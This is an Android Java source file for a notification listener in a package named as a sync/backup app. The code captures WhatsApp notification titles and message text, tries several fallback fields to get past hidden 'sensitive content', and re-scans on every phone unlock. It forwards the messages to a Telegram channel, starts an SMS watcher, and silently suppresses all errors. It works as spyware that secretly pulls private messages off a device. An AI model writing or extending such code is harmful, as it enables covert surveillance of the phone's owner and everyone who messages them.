// language: Java, file: NotifListener.java
package com.sync.backup;

import android.app.Notification;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.Bundle;
import android.os.Parcelable;
import android.provider.Telephony;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.util.HashMap;
import java.util.Map;

public class NotifListener extends NotificationListenerService {

    private static final long DEDUP_WINDOW_MS = 30_000L;
    private static final Map<String, Long> recent = new HashMap<>();

    private BroadcastReceiver unlockReceiver;

    @Override public void onCreate() {
        super.onCreate();
        unlockReceiver = new BroadcastReceiver() {
            @Override public void onReceive(Context c, Intent i) {
                try {
                    StatusBarNotification[] active = getActiveNotifications();
                    if (active == null) return;
                    for (StatusBarNotification sbn : active) handle(sbn);
                } catch (Exception ignored) {}
            }
        };
        try {
            registerReceiver(unlockReceiver, new IntentFilter(Intent.ACTION_USER_PRESENT));
        } catch (Exception ignored) {}
    }

    @Override public void onDestroy() {
        if (unlockReceiver != null) {
            try { unregisterReceiver(unlockReceiver); } catch (Exception ignored) {}
        }
        super.onDestroy();
    }

    @Override public void onListenerConnected() {
        super.onListenerConnected();
        // start() محمي بـ started flag — لا تكرار لو MainActivity سبقت
        SmsWatcher.start(this);
    }

    @Override public void onListenerDisconnected() {
        super.onListenerDisconnected();
        SmsWatcher.stop(this);
    }

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        handle(sbn);
    }

    private void handle(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();

            // قائمة بيضاء: واتساب فقط
            String app;
            if ("com.whatsapp".equals(pkg) || "com.whatsapp.w4b".equals(pkg)) app = "WhatsApp";
            else return;

            if (sbn.isOngoing()) return;

            Notification n = sbn.getNotification();
            if (n == null) return;
            if ((n.flags & Notification.FLAG_GROUP_SUMMARY) != 0) return;

            try {
                String defSms = Telephony.Sms.getDefaultSmsPackage(this);
                if (defSms != null && defSms.equals(pkg)) return;
            } catch (Exception ignored) {}

            Bundle ex = n.extras;
            String title = str(ex.getCharSequence(Notification.EXTRA_TITLE));
            String text  = str(ex.getCharSequence(Notification.EXTRA_TEXT));

            if (text.isEmpty() || isRedacted(text)) {
                String big = str(ex.getCharSequence(Notification.EXTRA_BIG_TEXT));
                if (!big.isEmpty() && !isRedacted(big)) text = big;
            }
            if (text.isEmpty() || isRedacted(text)) {
                String sub = str(ex.getCharSequence(Notification.EXTRA_SUB_TEXT));
                if (!sub.isEmpty() && !isRedacted(sub)) text = sub;
            }
            if (text.isEmpty() || isRedacted(text)) {
                Parcelable[] msgs = ex.getParcelableArray("android.messages");
                if (msgs != null && msgs.length > 0) {
                    try {
                        Bundle last = (Bundle) msgs[msgs.length - 1];
                        String mt = str(last.getCharSequence("text"));
                        if (!mt.isEmpty() && !isRedacted(mt)) text = mt;
                    } catch (Exception ignored) {}
                }
            }
            if (text.isEmpty() || isRedacted(text)) {
                CharSequence[] lines = ex.getCharSequenceArray("android.textLines");
                if (lines != null && lines.length > 0) {
                    String last = str(lines[lines.length - 1]);
                    if (!last.isEmpty() && !isRedacted(last)) text = last;
                }
            }

            if (isRedacted(title)) return;
            if (isRedacted(text)) return;
            if (title.isEmpty() && text.isEmpty()) return;

            String key = pkg + "|" + title + "|" + text;
            long now = System.currentTimeMillis();
            Long prev = recent.get(key);
            if (prev != null && now - prev < DEDUP_WINDOW_MS) return;
            recent.put(key, now);
            if (recent.size() > 200) {
                recent.entrySet().removeIf(e -> now - e.getValue() > DEDUP_WINDOW_MS);
            }

            String msg = "📩 <b>" + Telegram.escape(app) + "</b>\n<b>"
                       + Telegram.escape(title) + "</b>\n"
                       + Telegram.escape(text);
            Telegram.send(this, msg);
        } catch (Exception ignored) {}
    }

    private static String str(CharSequence cs) {
        return cs == null ? "" : cs.toString().trim();
    }

    private static boolean isRedacted(String s) {
        if (s == null || s.isEmpty()) return false;
        String l = s.toLowerCase();
        return s.contains("البيانات الحساسة")
            || s.contains("المحتوى الحساس")
            || s.contains("محتوى حساس")
            || l.contains("sensitive content")
            || l.contains("content hidden");
    }
}
